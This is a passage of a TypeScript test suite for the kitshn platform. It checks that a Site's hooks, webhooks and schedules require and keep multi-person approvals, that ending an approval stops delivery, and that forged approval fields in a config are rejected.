    expect(await send(f, "1", [build("a", ["box"]), build("b", ["box"])])).toMatchObject({ ok: true });
    f.sql.exec("DELETE FROM wires WHERE who='shop' AND target_id='box'");
    f.share(TWO, { targetKind: "card", targetId: "box", who: "shop" });
    f.changed();
    expect(await send(f, "2", [build("a", ["box"]), build("b", ["box"])])).toMatchObject(asks);
    const changed = await send(f, "3", [build("a", ["box"], "make new"), build("b", ["box"])]);
    if (changed.askId) await both(f, changed.askId);
    const done = await send(f, "3", [build("a", ["box"], "make new"), build("b", ["box"])]);
    expect(done).toMatchObject({ ok: true });
  });
});

describe("the hooks and webhooks of a Site on the approvals of several people", () => {
  const cardId = "site";
  const ADDRESS = "https://hooks.example.org/T0/secret-part";
  const active = {
    collections: { notes: {} },
    hooks: {
      contact: {
        target: { kind: "external", urlStore: { storeId: "vault", key: "URL" } },
        delivery: "queue",
      },
      mail: { target: { kind: "card", cardId: "mailer", path: "/in" } },
    },
    inbound: {
      ci: {
        auth: { secretStore: { storeId: "vault", key: "CI" } },
        target: { kind: "collection", collection: "notes" },
      },
    },
  };
  const ready = async (f: Fixture) => {
    putCard(f.sql, card("vault", { roomId: "garden" }));
    const workload = { driver: "url", url: "https://mail.example.org" };
    putCard(f.sql, card("mailer", { roomId: "garden", capabilities: { workload } as never }));
    for (const [key, value] of Object.entries({ URL: ADDRESS, CI: "ci-token" }))
      expect(
        await f.op("owner", "secrets.set", { cardId: "vault", key, value, preview: false }),
      ).toMatchObject({ ok: true });
  };
  const set = (f: Fixture, config: object = active, who = "bot") =>
    f.op(who, "site.configure", { cardId, active: config });
  const again = (f: Fixture, name: string, who = "bot") =>
    f.op(who, "site.configure", { cardId, again: name });
  const passed = async (f: Fixture, send: () => Promise<Answer>) => {
    const asked = await send();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await send();
    expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
    return asked.askId!;
  };
  const send = (f: Fixture, hook = "contact") => f.site().resolveHook(cardId, hook, false);
  const calls = (f: Fixture, token = "ci-token") => f.site().inboundSecretMatches(cardId, "ci", token);
  const views = async (f: Fixture) => {
    const answer = await f.op("owner", "site.approvals", { cardId });
    expect(answer, JSON.stringify(answer)).toMatchObject({ ok: true });
    return Object.fromEntries(
      answer.data.approvals.map((each: { name: string; approval: object }) => [each.name, each.approval]),
    );
  };
  const ENDED = { ok: false, permanent: true, status: 403 };

  scenario("people approve them once, and each call checks that again", async (f) => {
    await ready(f);
    const asked = await set(f);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    const seen = (await f.view("jo", asked.askId!))!;
    const page = seen.effects.join("\n");
    expect(seen.decision!.things!.map(({ name, short }) => `${name}: ${short}`)).toEqual([
      "contact: Whoever may use the app can send data to an address outside, with their name and groups",
      "mail: Whoever may use the app can send data to mailer, with their name and groups",
      "ci: Whoever has the key CI adds to notes",
    ]);
    expect(page).toContain(
      "Hook contact · Whoever may use the app can send data to an address outside, with their name and groups.",
    );
    expect(page).toContain("Hook contact · Sends a POST to the address in the key URL of vault.");
    expect(page).toContain("Hook mail · Sends to mailer, at the path /in.");
    expect(page).toContain("Webhook ci · Everybody who can open the app can call it, with that key.");
    expect(page).toContain("Webhook ci · Each call adds one entry to the collection notes.");
    expect(page).toContain("With it goes who sent it: their name and their groups.");
    // What gives somebody else power stands open, in no row.
    const open = seen.decision!.lines.filter(({ of }) => of === undefined).map(({ text }) => text);
    for (const text of [
      'Whoever can change URL or CI in vault decides where the data of "contact" goes and who can call "ci".',
      "Whoever controls mailer can give mailer another address.",
      "Who may use the app can change later, also to everybody on the internet.",
      "Nothing takes back what a call sent or a call wrote.",
    ])
      expect(open).toContain(text);
    expect(JSON.stringify(seen)).not.toContain("secret-part");
    expect((await send(f)).ok).toBe(false);
    await both(f, asked.askId);
    expect(await set(f)).toMatchObject({ ok: true });
    expect(await send(f)).toMatchObject({ ok: true, dispatch: { url: ADDRESS }, since: expect.any(Number) });
    expect(await send(f, "mail")).toMatchObject({ ok: true, targetCard: "mailer" });
    expect([await calls(f), await calls(f, "other")]).toEqual([true, false]);
    expect(Object.keys(await views(f))).toEqual(["hook:contact", "hook:mail", "webhook:ci"]);
  });

  scenario("each of them ends for itself, and starts again only on purpose", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    const end = (who: string, action: string) => f.op(who, "card.look_end", { cardId, request, action });
    expect(await end("jo", "hook:contact")).toMatchObject({ ok: true });
    expect(await send(f)).toMatchObject(ENDED);
    expect(await send(f, "mail")).toMatchObject({ ok: true });
    expect(await calls(f)).toBe(true);
    expect((await views(f))["hook:contact"]).toMatchObject({ ended: { why: "end", by: "jo" } });
    expect(await end("jo", "hook:contact")).toMatchObject({ ok: false, error: { code: "not-found" } });
    // The same config once more starts nothing, and says so.
    const same = await set(f);
    await both(f, same.askId);
    expect((await set(f)).data).toEqual({ changeId: expect.any(String), stopped: ["hook:contact"] });
    expect(await send(f)).toMatchObject(ENDED);
    const next = await passed(f, () => again(f, "hook:contact"));
    expect(next).not.toBe(request);
    expect(await send(f)).toMatchObject({ ok: true });
    expect(await views(f)).toMatchObject({
      "hook:contact": { request: next, ended: null },
      "hook:mail": { request, ended: null },
    });
    expect(await again(f, "hook:contact")).toEqual({ ok: true, data: { changeId: "0" } });
    expect(await end("owner", "webhook:ci")).toMatchObject({ ok: true });
    expect(await calls(f)).toBe(false);
  });

  scenario("a change of one asks for that one, also of a schedule that calls it", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    const next = { ...active, crons: { daily: { hook: "contact", schedule: "0 6 * * *" } } };
    const asked = await set(f, next);
    const page = (await f.view("jo", asked.askId!))!.effects.join("\n");
    expect(page).toContain('Hook contact · kitshn also starts it by itself, at "0 6 * * *" (UTC).');
    expect(page).not.toContain("Hook mail · ");
    await both(f, asked.askId);
    expect(await set(f, next)).toMatchObject({ ok: true });
    expect(await views(f)).toMatchObject({
      "hook:contact": { request: asked.askId },
      "hook:mail": { request },
      "webhook:ci": { request },
    });
  });

  scenario("they end with a lost share and with a Pause, and an error ends nothing", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    const real = ProductionKitshnV3.prototype as unknown as { deployRequests(any?: "any"): object | null };
    const orig = real.deployRequests;
    const broken = vi.spyOn(real, "deployRequests").mockImplementation(function (this: typeof real, any) {
      const requests = orig.call(this, any);
      const holds = () => {
        throw new Error("Exceeded allowed rows read");
      };
      return requests && { ...requests, holds };
    });
    expect(await send(f)).toMatchObject({ ok: false, permanent: false, code: "approvals" });
    expect(await calls(f)).toBe(false);
    broken.mockRestore();
    expect(await send(f)).toMatchObject({ ok: true });
    f.sql.exec("DELETE FROM wires WHERE id='jo'");
    // At once, also before kitshn wrote down that they ended.
    expect(await send(f)).toMatchObject(ENDED);
    f.changed();
    f.grant("garden", "jo", { id: "jo" });
    f.changed();
    expect(await send(f)).toMatchObject(ENDED);
    expect((await views(f))["hook:mail"]).toMatchObject({ ended: { why: "share" } });
    await passed(f, () => again(f, "hook:mail"));
    expect(await send(f, "mail")).toMatchObject({ ok: true });
    f.pause(true);
    expect(await send(f, "mail")).toMatchObject({ ok: false, code: "paused" });
    f.changed();
    f.pause(false);
    expect(await send(f, "mail")).toMatchObject(ENDED);
  });

  scenario("somebody who holds all of it alone keeps the hooks as before", async (f) => {
    await ready(f);
    expect(await set(f, active, "owner")).toMatchObject({ ok: true });
    expect(await views(f)).toEqual({});
    const plain = await send(f);
    expect(plain).toMatchObject({ ok: true });
    expect(plain).not.toHaveProperty("since");
    expect(await calls(f)).toBe(true);
  });

  scenario("nobody is asked for what cannot work, and nobody writes approvals into a config", async (f) => {
    await ready(f);
    const gone = { target: { kind: "card", cardId: "nowhere", path: "/" } };
    expect(await set(f, { hooks: { gone } })).toMatchObject({ ok: false, error: {} });
    expect(await again(f, "hook:none")).toMatchObject({ ok: false, error: { code: "not-found" } });
    expect(f.requests()).toEqual([]);
    const request = await passed(f, () => set(f));
    const forged = { ...active.hooks.contact, maxAttempts: 2, approval: request, grantedBy: "owner" };
    const next = await passed(f, () => set(f, { hooks: { contact: forged } }));
    expect((await views(f))["hook:contact"]).toMatchObject({ request: next });
    expect(loadGraph(f.sql).cards.get(cardId as never)!.capabilities.data!.config).toMatchObject({
      hooks: { contact: { grantedBy: "bot", approval: next } },
    });
  });

  scenario("what the open internet can start says so first", async (f) => {
    await ready(f);
    f.shareWith("everyone");
    const asked = await set(f);
    const { effects: page, decision } = (await f.view("jo", asked.askId!))!;
    expect(decision!.things!.find(({ name }) => name === "contact")!.short).toBe(
      "Everybody on the internet can send data to an address outside, with their name and groups",
    );
    expect(page.join()).toContain("Webhook ci · Everybody on the internet can call it, with that key.");
    // Whoever sends "mail" waits for its answer. `contact` has a queue.
    const open = decision!.lines.filter(({ of }) => of === undefined).map(({ text }) => text);
    expect(open).toContain('Everybody on the internet who sends "mail" reads the answer of mailer.');
    expect(open.join()).not.toContain('who sends "contact"');
    expect(page.join()).not.toContain("can change later");
  });

  scenario("Ask again counts only for the hook as it was on the page", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    await f.op("owner", "card.look_end", { cardId, request, action: "hook:contact" });
    const asked = await again(f, "hook:contact");
    expect((await f.view("jo", asked.askId!))!.effects.join()).toContain("the key URL of vault holds");
    await both(f, asked.askId);
    const other = { target: { ...active.hooks.contact.target, urlStore: { storeId: "vault", key: "CI" } } };
    await f.op("owner", "secrets.set", { cardId: "vault", key: "CI", value: ADDRESS, preview: false });
    await set(f, { ...active, hooks: { ...active.hooks, contact: other } }, "owner");
    f.sql.exec("DELETE FROM wires WHERE id='admin'");
    const answer = await again(f, "hook:contact");
    expect(answer.ok).toBe(false);
    expect(answer.askId).not.toBe(asked.askId);
  });

  scenario(
    "what waited since before the approvals is dropped, and a call sent again by hand goes out",
    async (f) => {
      await ready(f);
      await passed(f, () => set(f));
      const site = settings.SITE_DO!.getByName(crypto.randomUUID()) as unknown as DurableObjectStub<SiteDO>;
      const sent: string[] = [];
      // Else the queue starts by itself, and asks another kitshn than this one.
      await runInDurableObject(site, (object) => void Object.assign(object, { alarm: async () => {} }));
      const call = async (body: string) => {
        const target = {
          siteId: cardId,
          hook: "contact",
          targetCard: null,
          targetPlace: null,
          createdBy: null,
        };
        return (
          (await site.enqueue({ ...target, body, envelope: "raw", hop: 0, maxAttempts: 5 })) as { id: string }
        ).id;
      };
      /** The alarm of the queue asks kitshn where the hook goes, and sends what is due. */
      const alarm = async () => {
        const resolution = await send(f);
        await runInDurableObject(site, async (object) => {
          const fetcher = () => async (_url: string, init: RequestInit) => {
            sent.push(init.body as string);
            return new Response("ok");
          };
          const resolver = () => ({ siteMayAct: async () => true, resolveHook: async () => resolution });
          Object.assign(object, { resolver, fetcher });
          await SiteDO.prototype.alarm.call(object);
        });
      };
      const row = (id: string) =>
        runInDurableObject(
          site,
          (_, state) =>
            state.storage.sql
              .exec("SELECT status, last_error FROM hook_deliveries WHERE id=?", id)
              .toArray()[0],
        );
      const old = await call("old");
      await runInDurableObject(site, (_, state) =>
        state.storage.sql.exec("UPDATE hook_deliveries SET updated_at=1"),
      );
      await alarm();
      expect(await row(old)).toMatchObject({
        status: "failed",
        last_error: expect.stringContaining("not sent"),
      });
      const next = await call("new");
      await alarm();
      expect(await row(next)).toMatchObject({ status: "delivered" });
      await site.replay(old);
      await alarm();
      expect(sent).toEqual(["new", "old"]);
      // An ended hook sends nothing any more.
      const last = await call("last");
      f.sql.exec("DELETE FROM wires WHERE id='jo'");
      await alarm();
      expect(await row(last)).toMatchObject({
        status: "failed",
        last_error: expect.stringContaining("ended"),
      });
      expect(sent).toHaveLength(2);
    },
  );

  scenario("a deploy that changes nothing about them keeps the approvals", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    const deploy = async (config: object) => {
      const manifest = await manifestOf(FILES, { hostnames: [], active: config as never });
      return f.op("bot", "release.deploy", { cardId, manifest });
    };
    const { hooks } = active;
    const other = { ...active, hooks: { ...hooks, contact: { ...hooks.contact, maxAttempts: 2 } } };
    // A changed one asks for it, with the deploy.
    const changed = await deploy(other);
    expect(changed, JSON.stringify(changed)).toMatchObject(asks);
    const { things, lines } = (await f.view("jo", changed.askId!))!.decision!;
    expect(things!.map(({ name }) => name)).toEqual(["2 files", "2 settings", "contact"]);
    expect(lines.filter(({ of }) => of === undefined).map(({ text }) => text)).toContain(
      "The answers lose each other header that a release set before.",
    );
    const asked = await deploy(active);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const started = await deploy(active);
    expect(started, JSON.stringify(started)).toMatchObject({ ok: true });
    const { revision } = started.data;
    expect(await f.upload(revision)).toMatchObject([{ ok: true }, { ok: true }]);
    const manifest = await manifestOf(FILES, { hostnames: [], active: active as never });
    const live = await f.op("bot", "release.activate", { cardId, revision, manifest });
    expect(live, JSON.stringify(live)).toMatchObject({ ok: true });
    expect(await views(f)).toMatchObject({ "hook:contact": { request, ended: null } });
    expect(await send(f)).toMatchObject({ ok: true });
  });

  scenario("sends a call again on approvals, and asks nobody for one that is not there", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    const replay = { cardId, deliveryId: "d-1" };
    expect(await f.op("bot", "site.replay", replay)).toMatchObject({
      ok: false,
      error: { code: "not-found" },
    });
    const call = { id: "d-1", hook: "contact", status: "failed", createdAt: 0, updatedAt: 0, attempts: 1 };
    const rest = { maxAttempts: 1, nextRetryAt: null, targetCard: null, targetPlace: null };
    const delivery = { ...call, ...rest, lastStatus: null, lastError: null, createdBy: null };
    vi.spyOn(SiteDO.prototype, "delivery").mockResolvedValue(delivery as never);
    const sent = vi.spyOn(SiteDO.prototype, "replay").mockResolvedValue(delivery as never);
    const asked = await f.op("bot", "site.replay", replay);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    expect((await f.view("jo", asked.askId!))!.effects.join()).toContain(
      'Sends the call of the hook "contact"',
    );
    await both(f, asked.askId);
    expect(await f.op("bot", "site.replay", replay)).toMatchObject({ ok: true });
    expect(sent).toHaveBeenCalledTimes(1);
  });

  scenario("one call reads few rows and writes none", async (f) => {
    await ready(f);
    await set(f, active, "owner");
    const plain = [await f.costOf(() => send(f)), await f.costOf(() => calls(f))];
    await set(f, {}, "owner");
    await passed(f, () => set(f));
    const covered = [await f.costOf(() => send(f)), await f.costOf(() => calls(f))];
    // The people, their shares and the request: 27 rows more than a hook of one person, and nothing is written.
    expect([...plain, ...covered].map(({ rowsWritten }) => rowsWritten)).toEqual([0, 0, 0, 0]);
    // The same as before there were approvals for hooks.
    expect(plain.map(({ rowsRead }) => rowsRead)).toEqual([5, 5]);
    for (const { rowsRead } of covered) expect(rowsRead).toBeLessThanOrEqual(36);
  });
});

describe("what the hooks and webhooks of a Site keep to", () => {
  const cardId = "site";
  const ADDRESS = "https://hooks.example.org/T0/secret-part";
  const ext = (key: string) => ({ kind: "external", urlStore: { storeId: "vault", key } });
  const contact = { target: ext("URL"), delivery: "queue" };
  const mail = { target: { kind: "card", cardId: "mailer", path: "/in" } };
  const ci = {
    auth: { secretStore: { storeId: "vault", key: "CI" } },
    target: { kind: "collection", collection: "notes" },
  };
  const active = { collections: { notes: {} }, hooks: { contact, mail }, inbound: { ci } };
  const ready = async (f: Fixture) => {
    putCard(f.sql, card("vault", { roomId: "garden" }));
    const workload = { driver: "url", url: "https://mail.example.org" };
    putCard(f.sql, card("mailer", { roomId: "garden", capabilities: { workload } as never }));
    const values = { URL: ADDRESS, CI: "ci-token", OTHER: "https://other.example.org/x" };
    for (const [key, value] of Object.entries(values))
      expect(
        await f.op("owner", "secrets.set", { cardId: "vault", key, value, preview: false }),
      ).toMatchObject({ ok: true });
  };
  const set = (f: Fixture, config: object = active, who = "bot") =>
    f.op(who, "site.configure", { cardId, active: config });
  const again = (f: Fixture, name: string, who = "bot") =>
    f.op(who, "site.configure", { cardId, again: name });
  const passed = async (f: Fixture, send: () => Promise<Answer>) => {
    const asked = await send();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await send();
    expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
    return asked.askId!;
  };
  const end = (f: Fixture, request: string, action: string, who = "owner") =>
    f.op(who, "card.look_end", { cardId, request, action });
  const send = (f: Fixture, hook = "contact") => f.site().resolveHook(cardId, hook, false);
  const calls = (f: Fixture) => f.site().inboundSecretMatches(cardId, "ci", "ci-token");
  // oxlint-disable-next-line typescript/no-explicit-any
  const stored = (f: Fixture): any => loadGraph(f.sql).cards.get(cardId as never)!.capabilities.data!.config;
  const page = async (f: Fixture, id: string | undefined) => (await f.view("jo", id!))!.effects.join("\n");
  /** The queue of a Site, with an address that answers as told. */
  const queue = (f: Fixture) => {
    const site = settings.SITE_DO!.getByName(crypto.randomUUID()) as unknown as DurableObjectStub<SiteDO>;
    const sent: string[] = [];
    const answers: number[] = [];
    const quiet = runInDurableObject(site, (object) => void Object.assign(object, { alarm: async () => {} }));
    return {
      sent,
      answers,
      call: async (body: string) => {
        await quiet;
        return (await site.enqueue({
          siteId: cardId,
          hook: "contact",
          targetCard: null,
          targetPlace: null,
          createdBy: null,
          body,
          envelope: "raw",
          hop: 0,
          maxAttempts: 5,
        })) as { id: string };
      },
      /** Everything that waits is due now. */
      due: async () => {
        const resolution = await send(f);
        await runInDurableObject(site, async (object, state) => {
          state.storage.sql.exec(
            "UPDATE hook_deliveries SET next_retry_at=1 WHERE next_retry_at IS NOT NULL",
          );
          const fetcher = () => async (_url: string, init: RequestInit) => {
            sent.push(init.body as string);
            return new Response("", { status: answers.shift() ?? 200 });
          };
          const resolver = () => ({ siteMayAct: async () => true, resolveHook: async () => resolution });
          Object.assign(object, { resolver, fetcher });
          await SiteDO.prototype.alarm.call(object);
        });
      },
      row: (id: string) =>
        runInDurableObject(
          site,
          (_, state) =>
            state.storage.sql
              .exec("SELECT status, attempts, last_error FROM hook_deliveries WHERE id=?", id)
              .toArray()[0],
        ),
    };
  };
  const broken = () => {
    const real = ProductionKitshnV3.prototype as unknown as { deployRequests(any?: "any"): object | null };
    const orig = real.deployRequests;
    return vi.spyOn(real, "deployRequests").mockImplementation(function (this: typeof real, any) {
      const requests = orig.call(this, any);
      const holds = () => {
        throw new Error("Exceeded allowed rows read");
      };
      return requests && { ...requests, holds };
    });
  };

  for (const on of [true, false])
    scenario(`a call of an ordinary Site reads as on main, feature ${on ? "on" : "off"}`, async (f) => {
      await ready(f);
      expect(await set(f, active, "owner")).toMatchObject({ ok: true });
      f.flags.enabled = on;
      await send(f);
      const cost = async (work: () => Promise<unknown>) => (await f.costOf(work)).rowsRead;
      // `main` reads five for each of them.
      expect([
        await cost(() => send(f)),
        await cost(() => send(f, "mail")),
        await cost(() => calls(f)),
      ]).toEqual([5, 5, 5]);
    });

  scenario("a deploy with a changed webhook asks for it, and the old one works until then", async (f) => {
    await ready(f);
    const before = await passed(f, () => set(f));
    const next = { ...active, inbound: { ci: { ...ci, maxBodyBytes: 1000 } } };
    const manifest = await manifestOf(FILES, { hostnames: [], active: next as never });
    const deploy = () => f.op("bot", "release.deploy", { cardId, manifest });
    const asked = await deploy();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    expect(await page(f, asked.askId)).toContain(
      "Webhook ci · Each call adds one entry to the collection notes.",
    );
    await both(f, asked.askId);
    const { revision } = (await deploy()).data;
    expect(await calls(f)).toBe(true);
    expect(stored(f).inbound.ci).toMatchObject({ approval: before });
    await f.upload(revision);
    expect(await f.op("bot", "release.activate", { cardId, revision, manifest })).toMatchObject({ ok: true });
    expect(await calls(f)).toBe(true);
    expect(stored(f).inbound.ci).toMatchObject({ approval: asked.askId });
    // What did not change keeps the approvals that it had.
    expect(stored(f).hooks.contact).toMatchObject({ approval: before });
  });

  scenario("Ask again for a webhook refuses somebody who may not read its key", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    expect(await end(f, request, "webhook:ci")).toMatchObject({ ok: true });
    f.shareWith("kim", { level: "control" });
    // The hook says why.
    expect(await end(f, request, "hook:contact")).toMatchObject({ ok: true });
    expect(await again(f, "hook:contact", "kim")).toMatchObject({ ok: false, error: { code: "refused" } });
    const answer = await again(f, "webhook:ci", "kim");
    expect.soft(answer).toMatchObject({ ok: false });
    expect.soft(await calls(f)).toBe(answer.ok);
    expect.soft(stored(f).inbound.ci).toMatchObject({ approval: request });
  });

  scenario("a call that waited at End is not sent, also when one person starts the hook alone", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    const { call, due, sent, answers } = queue(f);
    answers.push(500);
    await call("waits");
    await due();
    expect(sent).toEqual(["waits"]);
    await end(f, request, "hook:contact");
    expect(await again(f, "hook:contact", "owner")).toMatchObject({ ok: true });
    await due();
    expect(sent).toEqual(["waits"]);
  });

  scenario("the page names whose access a kept hook uses", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    f.shareAll([{ id: "kim-two", targetId: "garden", who: "kim", requirements: TWO }]);
    const next = { ...active, hooks: { contact, mail, extra: { target: ext("OTHER") } } };
    const asked = await set(f, next, "kim");
    expect.soft(await page(f, asked.askId)).not.toContain("Hook contact: works with the access of: kim");
    await both(f, asked.askId);
    expect(await set(f, next, "kim")).toMatchObject({ ok: true });
    expect(stored(f).hooks.contact.grantedBy).toBe("bot");
  });

  scenario("the page says that the sender goes along, and that the answer comes back", async (f) => {
    await ready(f);
    const asked = await set(f);
    const text = await page(f, asked.askId);
    expect.soft(text).toContain("With it goes who sent it: their name and their groups.");
    // `mail` is `sync`: the visitor reads the answer of an app that they may not open.
    expect.soft(text).toMatch(/answer/);
  });

  scenario("the page of Ask again shows what the schedule sends", async (f) => {
    await ready(f);
    const crons = { daily: { hook: "contact", schedule: "0 6 * * *", payload: { all: "customers" } } };
    const request = await passed(f, () => set(f, { ...active, crons }));
    await end(f, request, "hook:contact");
    const asked = await again(f, "hook:contact");
    expect(await page(f, asked.askId)).toContain("Data that the schedule sends (values hidden)");
  });

  scenario("a queue hook takes a new call while kitshn cannot check the approvals", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    const spy = broken();
    const resolution = await send(f);
    spy.mockRestore();
    expect(resolution).toMatchObject({ ok: false, code: "approvals", permanent: false });
    // Without `held` the router answers 503 and queues nothing (`site-router.ts`).
    expect(resolution).toHaveProperty("held");
  });

  scenario("a refusal in a deploy promises approvals only to somebody who can ask for them", async (f) => {
    await ready(f);
    // An ordinary share of the Site, while the feature is on for the share of somebody else.
    f.shareWith("kim", { level: "control" });
    const manifest = await manifestOf(FILES, { hostnames: [], active: { hooks: { contact } } as never });
    const refused = await f.op("kim", "release.deploy", { cardId, manifest });
    expect(refused).toMatchObject({ ok: false, error: { code: "refused" } });
    const advised = await set(f, { hooks: { contact } }, "kim");
    expect(advised).toMatchObject({ ok: false, error: {} });
    expect(refused.error!.message).not.toContain("asks the people who can approve it");
  });

  scenario("a call waits through an error without an attempt, and goes out once", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    const { call, due, row, sent } = queue(f);
    const { id } = await call("one");
    const spy = broken();
    await due();
    await due();
    expect(await row(id)).toMatchObject({ status: "queued", attempts: 0 });
    spy.mockRestore();
    await due();
    await due();
    expect([await row(id), sent]).toEqual([expect.objectContaining({ status: "delivered" }), ["one"]]);
  });

  scenario("End, an error and new approvals send nothing that waited", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    const { call, due, row, sent, answers } = queue(f);
    answers.push(500);
    const { id } = await call("old");
    await due();
    await end(f, request, "hook:contact");
    const spy = broken();
    await due();
    spy.mockRestore();
    f.advance(1000);
    await passed(f, () => again(f, "hook:contact"));
    await due();
    expect(sent).toEqual(["old"]);
    expect(await row(id)).toMatchObject({
      status: "failed",
      last_error: expect.stringMatching(/not sent|ended/),
    });
  });

  scenario("a change of another hook drops nothing of this one", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    const { call, due, sent, answers } = queue(f);
    answers.push(500);
    await call("mine");
    await due();
    f.advance(1000);
    await passed(f, () =>
      set(f, { ...active, hooks: { contact, mail: { target: { ...mail.target, path: "/b" } } } }),
    );
    await due();
    expect(sent).toEqual(["mine", "mine"]);
  });

  scenario("a restart checks again, also before the login settings are there", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    f.flags.passkeys = false;
    f.flags.late = true;
    f.restart();
    expect([(await send(f)).ok, await calls(f)]).toEqual([true, true]);
    f.sql.exec("DELETE FROM wires WHERE id='jo'");
    f.restart();
    expect([(await send(f)).ok, await calls(f)]).toEqual([false, false]);
  });

  scenario("swapped, renamed or changed ones ask, each input that counts", async (f) => {
    await ready(f);
    const cron = { hook: "contact", schedule: "0 6 * * *" };
    const base = { ...active, crons: { daily: cron } };
    await passed(f, () => set(f, base));
    const hook = (more: object) => ({ ...base, hooks: { contact: { ...contact, ...more }, mail } });
    const { target } = mail;
    const changes: Record<string, object> = {
      swap: { ...base, hooks: { contact: mail, mail: contact } },
      rename: { ...base, crons: {}, hooks: { other: contact, mail } },
      key: hook({ target: ext("OTHER") }),
      envelope: hook({ envelope: "raw" }),
      delivery: hook({ delivery: "sync" }),
      level: hook({ level: "control" }),
      limit: hook({ rateLimit: false }),
      attempts: hook({ maxAttempts: 2 }),
      path: { ...base, hooks: { contact, mail: { target: { ...target, path: "/new" } } } },
      card: { ...base, hooks: { contact, mail: { target: { ...target, cardId: "api" } } } },
      schedule: { ...base, crons: { daily: { ...cron, schedule: "* * * * *" } } },
      payload: { ...base, crons: { daily: { ...cron, payload: 1 } } },
      second: { ...base, crons: { daily: cron, more: cron } },
      webhook: { ...base, inbound: { ci: { ...ci, target: { kind: "kv", key: "x" } } }, kv: true },
    };
    for (const [name, config] of Object.entries(changes)) {
      const asked = await set(f, config);
      expect(asked, name).toMatchObject(asks);
      expect(await page(f, asked.askId), name).toContain(
        "What runs by itself works on your approvals, as bot.",
      );
    }
  });

  scenario("no other way writes a request into the config", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    const forged = { hooks: { contact: { ...contact, approval: request, grantedBy: "bot" } } };
    const workload = { version: 1, grantedBy: null, config: { driver: "site" } };
    const data = { version: 1, grantedBy: null, config: forged };
    const made = {
      cardId: "copy",
      title: "Copy",
      roomId: "garden",
      placeId: null,
      capabilities: { workload, data },
    };
    for (const [name, input] of [
      ["card.create", made],
      ["card.set_capability", { cardId, capability: "data", config: forged }],
    ] as const)
      expect((await f.op("owner", name, input)).ok, name).toBe(false);
    // Undo of a change brings no ended or replaced approvals back.
    const { changeId } = (await set(f, { hooks: { mail } }, "owner")).data;
    expect(await f.op("owner", "change.undo", { changeId })).toMatchObject({ ok: false });
    // Set again after it was gone: another hook, also while the request still keeps `mail`.
    expect(stored(f).hooks.mail.approval).toBe(request);
    expect(await set(f)).toMatchObject(asks);
  });

  scenario("approvals for one change start nothing that somebody else changed since", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    const next = { ...active, hooks: { contact, mail: { target: { ...mail.target, path: "/new" } } } };
    const asked = await set(f, next);
    await both(f, asked.askId);
    await set(f, { ...active, hooks: { contact: { ...contact, maxAttempts: 2 }, mail } }, "owner");
    const answer = await set(f, next);
    expect(answer).toMatchObject(asks);
    expect(answer.askId).not.toBe(asked.askId);
  });

  scenario("a reader sees no names of people whom they do not see", async (f) => {
    await ready(f);
    await passed(f, () => set(f));
    f.shareWith("kim", { level: "view" });
    f.shareWith("everyone", { level: "view" });
    const { data } = await f.op("kim", "site.approvals", { cardId });
    expect(data.approvals).toHaveLength(3);
    for (const { approval } of data.approvals) expect(approval).toMatchObject({ by: [], people: 2 });
    expect(JSON.stringify(data)).not.toMatch(/owner|jo\b|secret-part/);
    expect(await f.as({ memberId: "everyone" }, "site.approvals", { cardId })).toMatchObject({ ok: false });
  });

  scenario("one approver on an ordinary share opens no webhook, as on main", async (f) => {
    await ready(f);
    f.unshare();
    f.grant("garden", "bot", { asks: "jo" });
    const only = { collections: { notes: {} }, inbound: { ci } };
    const { askId } = await set(f, only);
    const answer = { askId, answer: "approve", duration: "once", targetScope: "card", opScope: "op" };
    expect(await f.op("jo", "ask.answer", answer)).toMatchObject({ ok: true });
    expect(await set(f, only)).toMatchObject({ ok: true });
    expect(stored(f).inbound.ci).not.toHaveProperty("approval");
    expect(await calls(f)).toBe(false);
  });

  const release = async (f: Fixture, config: object, who = "bot") => {
    const manifest = await manifestOf(FILES, { hostnames: [], active: config as never });
    const deploy = () => f.op(who, "release.deploy", { cardId, manifest });
    let started = await deploy();
    if (started.askId) {
      await both(f, started.askId);
      started = await deploy();
    }
    if (!started.ok) return started;
    const { revision } = started.data;
    await f.upload(revision, FILES, who);
    return f.op(who, "release.activate", { cardId, revision, manifest });
  };
  /** A call failed once and waits. */
  const waiting = async (f: Fixture) => {
    const q = queue(f);
    q.answers.push(500);
    await q.call("waits");
    await q.due();
    expect(q.sent).toEqual(["waits"]);
    f.advance(1000);
    return q;
  };

  scenario("a webhook goes away, stays, or changes by its owner without a refusal", async (f) => {
    await ready(f);
    const request = await passed(f, () => set(f));
    expect(await release(f, active)).toMatchObject({ ok: true });
    expect(await calls(f)).toBe(true);
    // Files and another feature change, the webhook does not.
    expect(await release(f, { ...active, kv: true })).toMatchObject({ ok: true });
    expect(await calls(f)).toBe(true);
    expect(stored(f).inbound.ci.approval).toBe(request);
    expect(await set(f, { ...active, live: true }, "owner")).toMatchObject({ ok: true });
    expect(await calls(f)).toBe(true);
    expect(await set(f, { ...active, inbound: { ci: { ...ci, maxBodyBytes: 9 } } }, "owner")).toMatchObject({
      ok: true,
    });
    expect(await calls(f)).toBe(true);
    const { inbound: _gone, ...less } = active;
    expect(await release(f, less)).toMatchObject({ ok: true });
